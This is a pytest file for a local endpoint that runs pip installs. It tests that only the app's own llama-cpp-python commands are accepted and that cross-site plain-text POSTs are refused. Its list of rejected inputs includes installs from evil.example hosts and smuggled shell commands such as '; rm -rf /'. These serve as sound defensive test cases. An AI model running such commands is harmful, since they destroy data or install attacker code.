"""What /__install-llama will run, and who can ask it to.

Installing a package runs its code, so the endpoint accepts exactly the
commands the app itself offers. And a web page on another site can send a
"simple" text/plain POST without any CORS preflight, so POSTs must be JSON.
"""

import json
import urllib.error
import urllib.request

import pytest
from conftest import SUITE_URL

import comparator_backend as cb


def _post(path, payload, content_type="application/json"):
    req = urllib.request.Request(
        SUITE_URL + path,
        data=json.dumps(payload).encode(),
        method="POST",
        headers={"Content-Type": content_type},
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:  # nosec B310 - local test server
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read() or b"{}")


@pytest.mark.parametrize(
    "cmd",
    [
        "pip install llama-cpp-python",
        "pip install llama-cpp-python --extra-index-url https://abetlen.github.io/llama-cpp-python/whl/cu124",
        "pip install llama-cpp-python --dry-run",
        "pip install llama-cpp-python==0.3.16 --upgrade",
    ],
)
def test_the_commands_the_app_offers_are_accepted(cmd):
    status, body = _post("/__install-llama", {"pip": cmd})
    assert status == 200 and body["job_id"]


@pytest.mark.parametrize(
    "cmd",
    [
        "pip install llama-cpp-python attacker-pkg",
        "pip install llama-cpp-python --index-url http://evil.example/simple",
        "pip install llama-cpp-python --extra-index-url https://evil.example/whl/cu124",
        "pip install llama-cpp-python -r requirements.txt",
        "pip install llama-cpp-python ./local_pkg",
        "pip install llama-cpp-python git+https://evil.example/x.git",
        "pip install llama-cpp-python; rm -rf /",
        "pip install llama-cpp-python==0.3.16;evil",
        "pip install llama-cpp-pythonx",
    ],
)
def test_anything_else_is_refused_before_pip_runs(cmd):
    before = set(cb._install_jobs)
    status, _ = _post("/__install-llama", {"pip": cmd})
    assert status == 400
    assert set(cb._install_jobs) == before


def test_a_failed_pip_is_reported_as_failed():
    job = "pipfail-test"
    with cb._install_lock:
        cb._install_jobs[job] = {"state": "starting"}
    cb._run_install(job, "pip install llama-cpp-python --test-stub-exit=1")
    assert cb._install_jobs[job]["state"] == "error"
    assert cb._install_jobs[job]["error"] == "pip exited with code 1"


@pytest.mark.parametrize("content_type", ["text/plain", "application/x-www-form-urlencoded"])
def test_a_cross_site_simple_post_does_nothing(content_type):
    before = set(cb._install_jobs)
    status, _ = _post("/__install-llama", {"pip": "pip install llama-cpp-python"}, content_type)
    assert status == 415
    assert set(cb._install_jobs) == before


def test_json_with_a_charset_is_still_json():
    status, _ = _post(
        "/__install-llama",
        {"pip": "pip install llama-cpp-python --dry-run"},
        "application/json; charset=utf-8",
    )
    assert status == 200
